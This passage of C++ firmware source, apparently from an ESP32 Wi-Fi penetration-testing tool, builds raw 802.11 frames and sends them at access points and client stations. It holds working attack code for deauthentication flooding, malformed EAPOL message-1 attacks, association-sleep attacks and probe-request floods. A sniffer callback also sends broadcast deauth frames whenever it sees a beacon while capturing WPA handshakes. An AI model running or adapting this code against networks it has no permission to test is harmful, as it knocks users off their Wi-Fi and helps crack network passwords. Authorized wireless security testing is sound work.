                              0x2d, 0x1a, 0xad, 0x01, 0x17, 0xff, 
                              0xff, 0x00, 0x00, 0x7e, 0x00, 0x00, 
                              0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 
                              0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 
                              0x00, 0x00, 0x00, 0x00};

      uint8_t good_probe_req_packet[26 + fullLen + 40] = {};
      
      for (int i = 0; i < 26 + fullLen; i++)
        good_probe_req_packet[i] = prob_req_packet[i];

      for(int i = 0; i < 40; i++) 
        good_probe_req_packet[26 + fullLen + i] = postSSID[i];

      

      // Send packet
      esp_wifi_80211_tx(WIFI_IF_AP, good_probe_req_packet, sizeof(good_probe_req_packet), false);
      esp_wifi_80211_tx(WIFI_IF_AP, good_probe_req_packet, sizeof(good_probe_req_packet), false);
      esp_wifi_80211_tx(WIFI_IF_AP, good_probe_req_packet, sizeof(good_probe_req_packet), false);

      packets_sent = packets_sent + 3;
    }
  }
}

void WiFiScan::sendDeauthFrame(uint8_t bssid[6], int channel, uint8_t mac[6]) {
  WiFiScan::set_channel = channel;
  this->changeChannel(channel);
  delay(1);
  
  // Build AP source packet
  deauth_frame_default[4] = mac[0];
  deauth_frame_default[5] = mac[1];
  deauth_frame_default[6] = mac[2];
  deauth_frame_default[7] = mac[3];
  deauth_frame_default[8] = mac[4];
  deauth_frame_default[9] = mac[5];
  
  deauth_frame_default[10] = bssid[0];
  deauth_frame_default[11] = bssid[1];
  deauth_frame_default[12] = bssid[2];
  deauth_frame_default[13] = bssid[3];
  deauth_frame_default[14] = bssid[4];
  deauth_frame_default[15] = bssid[5];

  deauth_frame_default[16] = bssid[0];
  deauth_frame_default[17] = bssid[1];
  deauth_frame_default[18] = bssid[2];
  deauth_frame_default[19] = bssid[3];
  deauth_frame_default[20] = bssid[4];
  deauth_frame_default[21] = bssid[5];      

  // Send packet
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame_default, sizeof(deauth_frame_default), false);
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame_default, sizeof(deauth_frame_default), false);
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame_default, sizeof(deauth_frame_default), false);

  packets_sent = packets_sent + 3;

  // Build AP dest packet
  deauth_frame_default[4] = bssid[0];
  deauth_frame_default[5] = bssid[1];
  deauth_frame_default[6] = bssid[2];
  deauth_frame_default[7] = bssid[3];
  deauth_frame_default[8] = bssid[4];
  deauth_frame_default[9] = bssid[5];
  
  deauth_frame_default[10] = mac[0];
  deauth_frame_default[11] = mac[1];
  deauth_frame_default[12] = mac[2];
  deauth_frame_default[13] = mac[3];
  deauth_frame_default[14] = mac[4];
  deauth_frame_default[15] = mac[5];

  deauth_frame_default[16] = mac[0];
  deauth_frame_default[17] = mac[1];
  deauth_frame_default[18] = mac[2];
  deauth_frame_default[19] = mac[3];
  deauth_frame_default[20] = mac[4];
  deauth_frame_default[21] = mac[5];      

  // Send packet
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame_default, sizeof(deauth_frame_default), false);
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame_default, sizeof(deauth_frame_default), false);
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame_default, sizeof(deauth_frame_default), false);

  packets_sent = packets_sent + 3;
}

void WiFiScan::sendEapolBagMsg1(uint8_t bssid[6], int channel, uint8_t mac[6], uint8_t sec) {
  WiFiScan::set_channel = channel;
  this->changeChannel(channel);
  delay(1);

  uint8_t frame_size = 153;

  // Build packet
  eapol_packet_bad_msg1[4] = mac[0];
  eapol_packet_bad_msg1[5] = mac[1];
  eapol_packet_bad_msg1[6] = mac[2];
  eapol_packet_bad_msg1[7] = mac[3];
  eapol_packet_bad_msg1[8] = mac[4];
  eapol_packet_bad_msg1[9] = mac[5];

  eapol_packet_bad_msg1[10] = bssid[0];
  eapol_packet_bad_msg1[11] = bssid[1];
  eapol_packet_bad_msg1[12] = bssid[2];
  eapol_packet_bad_msg1[13] = bssid[3];
  eapol_packet_bad_msg1[14] = bssid[4];
  eapol_packet_bad_msg1[15] = bssid[5];

  eapol_packet_bad_msg1[16] = bssid[0];
  eapol_packet_bad_msg1[17] = bssid[1];
  eapol_packet_bad_msg1[18] = bssid[2];
  eapol_packet_bad_msg1[19] = bssid[3];
  eapol_packet_bad_msg1[20] = bssid[4];
  eapol_packet_bad_msg1[21] = bssid[5]; 

  /* Generate random Nonce */
  for (uint8_t i = 0; i < 32; i++) {
    eapol_packet_bad_msg1[49 + i] = esp_random() & 0xFF;
  }
  /* Update replay counter */
  for (uint8_t i = 0; i < 8; i++) {
    eapol_packet_bad_msg1[41 + i] = (packets_sent >> (56 - i * 8)) & 0xFF;
  }

  if(sec == WIFI_SECURITY_WPA3 || sec == WIFI_SECURITY_WPA3_ENTERPRISE || sec == WIFI_SECURITY_WAPI) {
    eapol_packet_bad_msg1[35] = 0x5f;     // Length 95 Bytes
    eapol_packet_bad_msg1[38] = 0xCB;     // Key‑Info (LSB)  Install|Ack|Pairwise, ver=3
    eapol_packet_bad_msg1[39] = 0x00;     // Key Length MSB
    eapol_packet_bad_msg1[40] = 0x00;     // Key Length LSB   (must be 0 with GCMP)
    frame_size = frame_size - 22;         // Adjust frame size for WPA3
  }

  // Send packet
  esp_wifi_80211_tx(WIFI_IF_AP, eapol_packet_bad_msg1, frame_size, false);

  packets_sent = packets_sent + 1;
}

/*void WiFiScan::sendEapolBagMsg1(uint8_t bssid[6], int channel, String dst_mac_str, uint8_t sec) {
  WiFiScan::set_channel = channel;
  this->changeChannel(channel);
  delay(1);

  uint8_t frame_size = 153;

  // Build packet
  sscanf(dst_mac_str.c_str(), "%2hhx:%2hhx:%2hhx:%2hhx:%2hhx:%2hhx", 
        &eapol_packet_bad_msg1[4], &eapol_packet_bad_msg1[5], &eapol_packet_bad_msg1[6], &eapol_packet_bad_msg1[7], &eapol_packet_bad_msg1[8], &eapol_packet_bad_msg1[9]);
  
  eapol_packet_bad_msg1[10] = bssid[0];
  eapol_packet_bad_msg1[11] = bssid[1];
  eapol_packet_bad_msg1[12] = bssid[2];
  eapol_packet_bad_msg1[13] = bssid[3];
  eapol_packet_bad_msg1[14] = bssid[4];
  eapol_packet_bad_msg1[15] = bssid[5];

  eapol_packet_bad_msg1[16] = bssid[0];
  eapol_packet_bad_msg1[17] = bssid[1];
  eapol_packet_bad_msg1[18] = bssid[2];
  eapol_packet_bad_msg1[19] = bssid[3];
  eapol_packet_bad_msg1[20] = bssid[4];
  eapol_packet_bad_msg1[21] = bssid[5]; 
  
  for (uint8_t i = 0; i < 32; i++) {
    eapol_packet_bad_msg1[49 + i] = esp_random() & 0xFF;
  }
  for (uint8_t i = 0; i < 8; i++) {
    eapol_packet_bad_msg1[41 + i] = (packets_sent >> (56 - i * 8)) & 0xFF;
  }

  if(sec == WIFI_SECURITY_WPA3 || sec == WIFI_SECURITY_WPA3_ENTERPRISE || sec == WIFI_SECURITY_WAPI) {
    eapol_packet_bad_msg1[35] = 0x5f;     // Length 95 Bytes
    eapol_packet_bad_msg1[38] = 0xCB;     // Key‑Info (LSB)  Install|Ack|Pairwise, ver=3
    eapol_packet_bad_msg1[39] = 0x00;     // Key Length MSB
    eapol_packet_bad_msg1[40] = 0x00;     // Key Length LSB   (must be 0 with GCMP)
    frame_size = frame_size - 22;         // Adjust frame size for WPA3
  }

  // Send packet
  esp_wifi_80211_tx(WIFI_IF_AP, eapol_packet_bad_msg1, frame_size, false);

  packets_sent = packets_sent + 1;
}*/

void WiFiScan::sendAssociationSleep(const char* ESSID, uint8_t bssid[6], int channel, uint8_t mac[6]) {
  WiFiScan::set_channel = channel;
  this->changeChannel(channel);
  delay(1);

  static uint16_t sequence_number = 0;

  // Build packet
  association_packet[10] = mac[0];
  association_packet[11] = mac[1];
  association_packet[12] = mac[2];
  association_packet[13] = mac[3];
  association_packet[14] = mac[4];
  association_packet[15] = mac[5];

  association_packet[4] = bssid[0];
  association_packet[5] = bssid[1];
  association_packet[6] = bssid[2];
  association_packet[7] = bssid[3];
  association_packet[8] = bssid[4];
  association_packet[9] = bssid[5];

  association_packet[16] = bssid[0];
  association_packet[17] = bssid[1];
  association_packet[18] = bssid[2];
  association_packet[19] = bssid[3];
  association_packet[20] = bssid[4];
  association_packet[21] = bssid[5];

  /* Set Sequence Control */
  association_packet[23] = (sequence_number >> 8) & 0xFF; // Sequence Number MSB
  association_packet[22] = sequence_number & 0xFF;        // Sequence Number LSB

  /* SSID tag */
  association_packet[29] = (uint8_t)strlen((char *)ESSID); // SSID Length
  memcpy(&association_packet[30], ESSID, strlen((char *)ESSID)); // SSID

  /* Supported Rates tag */
  uint16_t offset = 30 + strlen((char *)ESSID); // Offset after SSID);
  association_packet[offset++] = 0x01; // Supported Rates tag
  association_packet[offset++] = 0x04; // Length
  association_packet[offset++] = 0x82;  // 1 Mbps
  association_packet[offset++] = 0x04;  // 2 Mbps
  association_packet[offset++] = 0x0b;  // 5.5 Mbps
  association_packet[offset++] = 0x16;  // 11 Mbps

  /* Power Capability tag */
  association_packet[offset++] = 0x21; // Power Capability tag
  association_packet[offset++] = 0x02; // Length
  association_packet[offset++] = 0x01; // Min Tx Power
  association_packet[offset++] = 0x15; // Max Tx Power

  /* Supported Channels tag */
  association_packet[offset++] = 0x24; // Supported Channels tag
  association_packet[offset++] = 0x02; // Length
  association_packet[offset++] = 0x01; // First Channel
  association_packet[offset++] = 0x0d; // Last Channel

  /* RSN tag */
  association_packet[offset++] = 0x30; // RSN tag
  association_packet[offset++] = 0x14; // Length
  association_packet[offset++] = 0x01; // Version MSB
  association_packet[offset++] = 0x00; // Version LSB
  association_packet[offset++] = 0x00; // Group Cipher Suite OUI MSB
  association_packet[offset++] = 0x0F; // Group Cipher Suite OUI LSB
  association_packet[offset++] = 0xAC; // Group Cipher Suite OUI LSB
  association_packet[offset++] = 0x04; // Group Cipher Suite Type (AES-CCMP)
  association_packet[offset++] = 0x01; // Pairwise Cipher Suite Count
  association_packet[offset++] = 0x00; // Pairwise Cipher Suite Count MSB
  association_packet[offset++] = 0x00; // Pairwise Cipher Suite OUI MSB
  association_packet[offset++] = 0x0F; // Pairwise Cipher Suite OUI LSB
  association_packet[offset++] = 0xAC; // Pairwise Cipher Suite OUI LSB
  association_packet[offset++] = 0x04; // Pairwise Cipher Suite Type (AES-CCMP)
  association_packet[offset++] = 0x01; // AKM Suite Count
  association_packet[offset++] = 0x00; // AKM Suite Count MSB
  association_packet[offset++] = 0x00; // AKM Suite OUI MSB
  association_packet[offset++] = 0x0f; // AKM Suite OUI MSB
  association_packet[offset++] = 0xAC; // AKM Suite OUI LSB
  association_packet[offset++] = 0x02; // AKM Suite OUI LSB (WPA2-PSK)
  association_packet[offset++] = 0x0c; // RSN Capabilities MSB
  association_packet[offset++] = 0x00; // RSN Capabilities LSB

  /* Supported Operating Classes tag */
  association_packet[offset++] = 0x3b; // Supported Operating Classes tag
  association_packet[offset++] = 0x14; // Length
  association_packet[offset++] = 0x51; // Current Operating Class 1 (2.4 GHz)
  /* alternate Operating Class */
  association_packet[offset++] = 0x86; // Operating Class 2 (5 GHz)
  association_packet[offset++] = 0x85; // Operating Class 3 (6 GHz)
  association_packet[offset++] = 0x84; // Operating Class 4 (60 GHz)
  association_packet[offset++] = 0x83; // Operating Class 5 (60 GHz)
  association_packet[offset++] = 0x81; // Operating Class 6 (60 GHz)
  association_packet[offset++] = 0x7f; // Operating Class 7 (60 GHz)
  association_packet[offset++] = 0x7e; // Operating Class 8 (60 GHz)
  association_packet[offset++] = 0x7d; // Operating Class 9 (60 GHz)
  association_packet[offset++] = 0x7c; // Operating Class 10 (60 GHz)
  association_packet[offset++] = 0x7b; // Operating Class 11 (60 GHz)
  association_packet[offset++] = 0x7a; // Operating Class 12 (60 GHz)
  association_packet[offset++] = 0x79; // Operating Class 13 (60 GHz)
  association_packet[offset++] = 0x78; // Operating Class 14 (60 GHz)
  association_packet[offset++] = 0x77; // Operating Class 15 (60 GHz)
  association_packet[offset++] = 0x76; // Operating Class 16 (60 GHz)
  association_packet[offset++] = 0x75; // Operating Class 17 (60 GHz)
  association_packet[offset++] = 0x74; // Operating Class 18 (60 GHz)
  association_packet[offset++] = 0x73; // Operating Class 19 (60 GHz)
  association_packet[offset++] = 0x51; // Operating Class 20 (2.4 GHz)

  /* Vendor Specific tag */
  association_packet[offset++] = 0xdd; // Vendor Specific tag
  association_packet[offset++] = 0x0a; // Length
  association_packet[offset++] = 0x00;
  association_packet[offset++] = 0x10;
  association_packet[offset++] = 0x18;
  association_packet[offset++] = 0x02;
  association_packet[offset++] = 0x00;
  association_packet[offset++] = 0x00;
  association_packet[offset++] = 0x10;
  association_packet[offset++] = 0x00;
  association_packet[offset++] = 0x00;
  association_packet[offset++] = 0x02;

  // Send packet
  esp_wifi_80211_tx(WIFI_IF_AP, association_packet, offset, false);

  packets_sent = packets_sent + 1;
}


void WiFiScan::sendBadMsgAttack(uint32_t currentTime, bool all) {
  const bool guided_profile = guided_attack_profile;
  if (guided_profile) {
    for (int i = 0; i < access_points->size(); ++i) {
      AccessPoint access_point = access_points->get(i);
      if (access_point.attack_scope != ATTACK_AP_SCOPE_ALL_STATIONS &&
          access_point.attack_scope != ATTACK_AP_SCOPE_PICK_STATIONS) continue;
      for (int x = 0; x < access_point.stations->size(); ++x) {
        const int station_index = access_point.stations->get(x);
        if (access_point.attack_scope == ATTACK_AP_SCOPE_ALL_STATIONS ||
            stations->get(station_index).selected) {
          this->sendEapolBagMsg1(access_point.bssid, access_point.channel,
                                stations->get(station_index).mac, access_point.sec);
        }
      }
    }
    return;
  }
  if (!all) {
    for (int i = 0; i < access_points->size(); i++) {
      AccessPoint access_point = access_points->get(i);

      for (int x = 0; x < access_point.stations->size(); x++) {
        if (stations->get(access_point.stations->get(x)).selected) {
          //for (int s = 0; s < 20; s++) {
            this->sendEapolBagMsg1(access_point.bssid,
                                    access_point.channel,
                                    stations->get(access_point.stations->get(x)).mac,
                                    access_point.sec);
          //}
        }
      }
    }
  }
  else {
    for (int i = 0; i < access_points->size(); i++) {
      AccessPoint access_point = access_points->get(i);
      if (access_point.selected) {
        for (int x = 0; x < access_point.stations->size(); x++) {
          //for (int s = 0; s < 20; s++) {
            this->sendEapolBagMsg1(access_point.bssid,
                                    access_point.channel,
                                    stations->get(access_point.stations->get(x)).mac,
                                    access_point.sec);
          //}
        }
      }
    }
  }
}

void WiFiScan::sendAssocSleepAttack(uint32_t currentTime, bool all) {
  const bool guided_profile = guided_attack_profile;
  if (guided_profile) {
    for (int i = 0; i < access_points->size(); ++i) {
      AccessPoint access_point = access_points->get(i);
      if (access_point.attack_scope != ATTACK_AP_SCOPE_ALL_STATIONS &&
          access_point.attack_scope != ATTACK_AP_SCOPE_PICK_STATIONS) continue;
      for (int x = 0; x < access_point.stations->size(); ++x) {
        const int station_index = access_point.stations->get(x);
        if (access_point.attack_scope == ATTACK_AP_SCOPE_ALL_STATIONS ||
            stations->get(station_index).selected) {
          this->sendAssociationSleep(access_point.essid.c_str(), access_point.bssid,
                                     access_point.channel, stations->get(station_index).mac);
        }
      }
    }
    return;
  }
  if (!all) {
    for (int i = 0; i < access_points->size(); i++) {
      AccessPoint access_point = access_points->get(i);
      for (int x = 0; x < access_point.stations->size(); x++) {
        if (stations->get(access_point.stations->get(x)).selected) {
          this->sendAssociationSleep(access_point.essid.c_str(), access_point.bssid,
                                  access_point.channel,
                                  stations->get(access_point.stations->get(x)).mac);
        }
      }
    }
  }
  else {
    for (int i = 0; i < access_points->size(); i++) {
      AccessPoint access_point = access_points->get(i);
      if (access_point.selected) {
        for (int x = 0; x < access_point.stations->size(); x++) {
          this->sendAssociationSleep(access_point.essid.c_str(), access_point.bssid,
                                  access_point.channel,
                                  stations->get(access_point.stations->get(x)).mac);
        }
      }
    }
  }
}



void WiFiScan::wifiSnifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  extern WiFiScan wifi_scan_obj;
  wifi_promiscuous_pkt_t *snifferPacket = (wifi_promiscuous_pkt_t*)buf;
  int len = snifferPacket->rx_ctrl.sig_len;

  char src_addr[] = "00:00:00:00:00:00";
  char dst_addr[] = "00:00:00:00:00:00";
  getMAC(src_addr, snifferPacket->payload, 10);
  getMAC(dst_addr, snifferPacket->payload, 4);

  String display_string = "";

  #ifdef HAS_SCREEN
    int buff = display_obj.display_buffer->size();
  #else
    int buff = 0;
  #endif

  if ((wifi_scan_obj.currentScanMode != WIFI_SCAN_CHAN_ANALYZER) &&
      (wifi_scan_obj.currentScanMode != WIFI_SCAN_PACKET_RATE) &&
      (wifi_scan_obj.currentScanMode != WIFI_SCAN_CHAN_ACT)) {

    if (type == WIFI_PKT_MGMT)
    {
      len -= 4;
      const wifi_ieee80211_packet_t *ipkt = (wifi_ieee80211_packet_t *)snifferPacket->payload;
      const WifiMgmtHdr *hdr = &ipkt->hdr;

      // If we dont the buffer size is not 0, don't write or else we get CORRUPT_HEAP
      #ifdef HAS_SCREEN
        #if defined(HAS_ILI9341) || (defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) || \
            defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV) // GCOVR_EXCL_LINE
          if (snifferPacket->payload[0] == 0x80) // GCOVR_EXCL_LINE -- requires live WiFi capture.
          {
            num_beacon++; // GCOVR_EXCL_LINE
          }
          else if ((snifferPacket->payload[0] == 0xA0 || snifferPacket->payload[0] == 0xC0 )) // GCOVR_EXCL_LINE
          {
            num_deauth++; // GCOVR_EXCL_LINE
          }
          else if (snifferPacket->payload[0] == 0x40) // GCOVR_EXCL_LINE
          {
            num_probe++; // GCOVR_EXCL_LINE
          }
        #else
          if (snifferPacket->payload[0] == 0x80)
            display_string.concat(";grn;");
          else if ((snifferPacket->payload[0] == 0xA0 || snifferPacket->payload[0] == 0xC0 ))
            display_string.concat(";red;");
          else if (snifferPacket->payload[0] == 0x40)
            display_string.concat(";cyn;");
          else
            display_string.concat(";mgn;");
        #endif
      #endif
    }
    else {
      #ifdef HAS_SCREEN
        #if !defined(HAS_ILI9341) && !(defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) && \
            !defined(MARAUDER_CARDPUTER) && !defined(MARAUDER_CARDPUTER_ADV) // GCOVR_EXCL_LINE
          display_string.concat(";wht;");
        #endif
      #endif
    }

    display_string.concat(screenMac(src_addr));
    display_string.concat(" -> ");
    display_string.concat(screenMac(dst_addr));

    int temp_len = display_string.length();

    #ifdef HAS_SCREEN
      // Fill blank space
      for (int i = 0; i < 40 - temp_len; i++)
      {
        display_string.concat(" ");
      }
        
      #ifdef SCREEN_BUFFER
        #if !defined(HAS_ILI9341) && !(defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) && \
            !defined(MARAUDER_CARDPUTER) && !defined(MARAUDER_CARDPUTER_ADV) // GCOVR_EXCL_LINE
          if (display_obj.display_buffer->size() >= 10)
            return;

          display_obj.queueLine(display_string);
          Serial.println(display_string);
        #endif
      #endif
    #endif

    buffer_obj.append(snifferPacket, len);
  }
  else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_CHAN_ANALYZER) {
    wifi_scan_obj._analyzer_value++;
    if (wifi_scan_obj.analyzer_frames_recvd < 254)
      wifi_scan_obj.analyzer_frames_recvd++;

    if (wifi_scan_obj.analyzer_frames_recvd >= ANALYZER_NAME_REFRESH) {
      if (type == WIFI_PKT_MGMT) { // It's management
        len -= 4;
        if ((snifferPacket->payload[0] == 0x80) && (buff == 0)) { // It's a beacon
          // Get source addr
          char addr[] = "00:00:00:00:00:00";
          getMAC(addr, snifferPacket->payload, 10);

          // Show us RSSI
          display_string.concat(snifferPacket->rx_ctrl.rssi);
          display_string.concat(" ");

          // Get ESSID if exists else give BSSID to display string
          if (snifferPacket->payload[37] <= 0) // There is no ESSID. Just add BSSID
            display_string.concat(addr);
          else { // There is an ESSID. Add it
            for (int i = 0; i < snifferPacket->payload[37]; i++)
            {
              display_string.concat((char)snifferPacket->payload[i + 38]);
            }
          }
        }
        wifi_scan_obj.analyzer_name_string = display_string;
        wifi_scan_obj.analyzer_frames_recvd = 0;
        wifi_scan_obj.analyzer_name_update = true;
      }
    }
  }
  else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_CHAN_ACT) {
    #ifndef HAS_DUAL_BAND
      wifi_scan_obj.channel_activity[wifi_scan_obj.set_channel - 1] = wifi_scan_obj.channel_activity[wifi_scan_obj.set_channel - 1] + 1;
    #else
      wifi_scan_obj.channel_activity[wifi_scan_obj.dual_band_channel_index] = wifi_scan_obj.channel_activity[wifi_scan_obj.dual_band_channel_index] + 1;
    #endif
  }
  else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_PACKET_RATE) {
    if (type == WIFI_PKT_MGMT)
        len -= 4;

    bool found = false;
    // Get the source addr
    char addr[] = "00:00:00:00:00:00";
    getMAC(addr, snifferPacket->payload, 10);
    uint16_t targ_index = 0;
    AccessPoint targ_ap;
    Station targ_sta;

    // Check list of APs
    for (int i = 0; i < access_points->size(); i++) {
      AccessPoint access_point = access_points->get(i);
      if (access_point.selected) {

        uint8_t src_addr_bytes[6];
        uint8_t dst_addr_bytes[6];
        wifi_scan_obj.getMAC(src_addr_bytes, snifferPacket->payload, 10);
        wifi_scan_obj.getMAC(dst_addr_bytes, snifferPacket->payload, 4);

        // Compare AP to source
        for (int x = 0; x < 6; x++) {
          if (src_addr_bytes[x] != access_point.bssid[x]) {
            found = false;
            break;
          }
          else
            found = true;
        }
        // Compare AP to destination
        if (!found) {
          for (int x = 0; x < 6; x++) {
            if (dst_addr_bytes[x] != access_point.bssid[x]) {
              found = false;
              break;
            }
            else
              found = true;
          }
        }

        if (found) {
          targ_ap = access_point;
          targ_index = i;
          break;
        }
      }
    }

    // Update AP
    if (found) {
      if (targ_ap.packets < 65530) {
        targ_ap.packets = targ_ap.packets + 1;
        access_points->set(targ_index, targ_ap);
      }

      // Add frame to PCAP
      buffer_obj.append(snifferPacket, len);
      
      return;
    }

    // Check list of Stations
    for (int i = 0; i < stations->size(); i++) {
      Station station = stations->get(i);
      if (station.selected) {
        uint8_t src_addr_bytes[6];
        uint8_t dst_addr_bytes[6];
        wifi_scan_obj.getMAC(src_addr_bytes, snifferPacket->payload, 10);
        wifi_scan_obj.getMAC(dst_addr_bytes, snifferPacket->payload, 4);

        // Compare AP bssid to ssid of recvd packet
        for (int x = 0; x < 6; x++) {
          if (src_addr_bytes[x] != station.mac[x]) {
            found = false;
            break;
          }
          else
            found = true;
        }

        if (!found) {
          for (int x = 0; x < 6; x++) {
            if (dst_addr_bytes[x] != station.mac[x]) {
              found = false;
              break;
            }
            else
              found = true;
          }
        }

        if (found) {
          targ_sta = station;
          targ_index = i;
          break;
        }
      }
    }

    // Update AP
    if (found) {
      if (targ_sta.packets < 65530) {
        targ_sta.packets = targ_sta.packets + 1;
        stations->set(targ_index, targ_sta);
      }
      buffer_obj.append(snifferPacket, len);
      return;
    }
  }
}

uint32_t WiFiScan::getCompleteEapol(int check_index) {
  uint32_t total_complete = 0;
  if (check_index < 0) {
    for (int i = 0; i < access_points->size(); i++) {
      AccessPoint access_point = access_points->get(i);
      if ((access_point.has_msg_1) &&
          (access_point.has_msg_2) &&
          (access_point.has_msg_3) &&
          (access_point.has_msg_4))
        total_complete++;
    }
  } else {
    AccessPoint access_point = access_points->get(check_index);
    if ((access_point.has_msg_1) &&
        (access_point.has_msg_2) &&
        (access_point.has_msg_3) &&
        (access_point.has_msg_4))
      total_complete++;
  }

  return total_complete;
}

void WiFiScan::eapolSnifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  extern WiFiScan wifi_scan_obj;

  bool is_beacon = false;
  bool is_eapol = false;
  int ap_index = -1;
  char addr[] = "00:00:00:00:00:00";
  char addr2[] = "00:00:00:00:00:00";
  String essid = "";
  String bssid = "";
  
  wifi_promiscuous_pkt_t *snifferPacket = (wifi_promiscuous_pkt_t*)buf;
  int len = snifferPacket->rx_ctrl.sig_len;


  if (type == WIFI_PKT_MGMT)
  {
    len -= 4;
    wifi_scan_obj.mgmt_frames++;
    const wifi_ieee80211_packet_t *ipkt = (wifi_ieee80211_packet_t *)snifferPacket->payload;
    const WifiMgmtHdr *hdr = &ipkt->hdr;

    // Do our counts
    if (snifferPacket->payload[0] == 0x40) { // Probe request
      wifi_scan_obj.req_frames++;
      return;
    }
    else if (snifferPacket->payload[0] == 0x50) { // Probe response
      wifi_scan_obj.resp_frames++;
      return;
    }
    else if (snifferPacket->payload[0] == 0x80) { // Beacon
      is_beacon = true;
      wifi_scan_obj.beacon_frames++;
      getMAC(addr, snifferPacket->payload, 10);
      ap_index = wifi_scan_obj.checkMatchAP(addr);
      if (ap_index < 0) { // Check for existing AP in list. Create if not found
        if (!wifi_scan_obj.checkMem(
                sizeof(AccessPoint) + sizeof(LinkedList<uint16_t>) + 128))
          return;

        if (snifferPacket->payload[37] > 0) {
          for (int i = 0; i < snifferPacket->payload[37]; i++)
            essid.concat((char)snifferPacket->payload[i + 38]);
        }

        bssid.concat(addr);

        if (essid == "")
          essid = bssid;

        uint8_t security_type = wifi_scan_obj.getSecurityType(snifferPacket->payload, len);

        AccessPoint ap;
        ap.essid = essid;
        ap.channel = snifferPacket->rx_ctrl.channel;
        ap.bssid[0] = snifferPacket->payload[10];
        ap.bssid[1] = snifferPacket->payload[11];
        ap.bssid[2] = snifferPacket->payload[12];
        ap.bssid[3] = snifferPacket->payload[13];
        ap.bssid[4] = snifferPacket->payload[14];
        ap.bssid[5] = snifferPacket->payload[15];
        ap.selected = false;
        ap.stations = new LinkedList<uint16_t>();
        ap.has_msg_1 = false;
        ap.has_msg_2 = false;
        ap.has_msg_3 = false;
        ap.has_msg_4 = false;
        ap.beacon[0] = snifferPacket->payload[34];
        ap.beacon[1] = snifferPacket->payload[35];
        ap.sec = security_type;
        ap.wps = false;
        ap.packets = 0;
        if (!marauder::memoryGuardedAdd(access_points, ap))
          delete ap.stations;
      }
    }
    else if (snifferPacket->payload[0] == 0xC0) { // Deauth
      wifi_scan_obj.deauth_frames++;
      return;
    }
  } else {
    wifi_scan_obj.data_frames++;
  }

  getMAC(addr, snifferPacket->payload, 10);
  ap_index = wifi_scan_obj.checkMatchAP(addr);

  if (ap_index < 0) {
    getMAC(addr2, snifferPacket->payload, 4);
    ap_index = wifi_scan_obj.checkMatchAP(addr2);
  }

  #ifdef HAS_SCREEN
    int buff = display_obj.display_buffer->size();
  #else
    int buff = 0;
  #endif

  // Get min/max rssi
  if (snifferPacket->rx_ctrl.rssi < wifi_scan_obj.min_rssi)
    wifi_scan_obj.min_rssi = snifferPacket->rx_ctrl.rssi;
  
  if (snifferPacket->rx_ctrl.rssi > wifi_scan_obj.max_rssi)
    wifi_scan_obj.max_rssi = snifferPacket->rx_ctrl.rssi;

  
  bool filter = wifi_scan_obj.filterActive() ||
                wifi_scan_obj.currentScanMode == WIFI_SCAN_ACTIVE_LIST_EAPOL;

  // Apply target restrictions before transmitting deauthentication frames.
  if (filter) {
    if ((ap_index < 0) || (!access_points->get(ap_index).selected)) {
      return;
    }
  }

  // Found beacon frame. Decide whether to deauth
  if (wifi_scan_obj.send_deauth) {
    if (snifferPacket->payload[0] == 0x80) {    
      // Build packet

      // Other attack modes can leave a unicast destination in this shared frame.
      memset(wifi_scan_obj.deauth_frame_default + 4, 0xff, 6);
      
      wifi_scan_obj.deauth_frame_default[10] = snifferPacket->payload[10];
      wifi_scan_obj.deauth_frame_default[11] = snifferPacket->payload[11];
      wifi_scan_obj.deauth_frame_default[12] = snifferPacket->payload[12];
      wifi_scan_obj.deauth_frame_default[13] = snifferPacket->payload[13];
      wifi_scan_obj.deauth_frame_default[14] = snifferPacket->payload[14];
      wifi_scan_obj.deauth_frame_default[15] = snifferPacket->payload[15];
    
      wifi_scan_obj.deauth_frame_default[16] = snifferPacket->payload[10];
      wifi_scan_obj.deauth_frame_default[17] = snifferPacket->payload[11];
      wifi_scan_obj.deauth_frame_default[18] = snifferPacket->payload[12];
      wifi_scan_obj.deauth_frame_default[19] = snifferPacket->payload[13];
      wifi_scan_obj.deauth_frame_default[20] = snifferPacket->payload[14];
      wifi_scan_obj.deauth_frame_default[21] = snifferPacket->payload[15];      
    
      // Send packet
      for (int i = 0; i < 5; i++)
        esp_wifi_80211_tx(WIFI_IF_AP, wifi_scan_obj.deauth_frame_default, sizeof(wifi_scan_obj.deauth_frame_default), false);
      delay(1);
    }


  }

  uint8_t handshake_msg = 0;

  int eapol_offset = -1;

  if (snifferPacket->payload[30] == 0x88 && snifferPacket->payload[31] == 0x8e)
    eapol_offset = 32;
  else if (snifferPacket->payload[32] == 0x88 && snifferPacket->payload[33] == 0x8e)
    eapol_offset = 34;

  if (eapol_offset > 0)
  {
    is_eapol = true;
    wifi_scan_obj.eapol_frames++;
    Serial.print(F("Received EAPOL: "));

    getMAC(addr, snifferPacket->payload, 10);

    Serial.print(addr);
    Serial.println();

    // Get the handshake sequence number
    int key_info_offset = eapol_offset + 5;

    if (key_info_offset + 1 < len)
    {
      uint16_t key_info = (snifferPacket->payload[key_info_offset] << 8) |
                           snifferPacket->payload[key_info_offset + 1];

      bool key_ack = key_info & (1 << 7);
      bool key_mic = key_info & (1 << 8);
      bool secure  = key_info & (1 << 9);

      if ( key_ack && !key_mic && !secure ) {
        handshake_msg = 1;
        if (ap_index >= 0) {
          AccessPoint temp_ap = access_points->get(ap_index);
          temp_ap.has_msg_1 = true;
          access_points->set(ap_index, temp_ap);
        }
      }
      else if ( !key_ack && key_mic && !secure ) {
        handshake_msg = 2;
        if (ap_index >= 0) {
          AccessPoint temp_ap = access_points->get(ap_index);
          temp_ap.has_msg_2 = true;
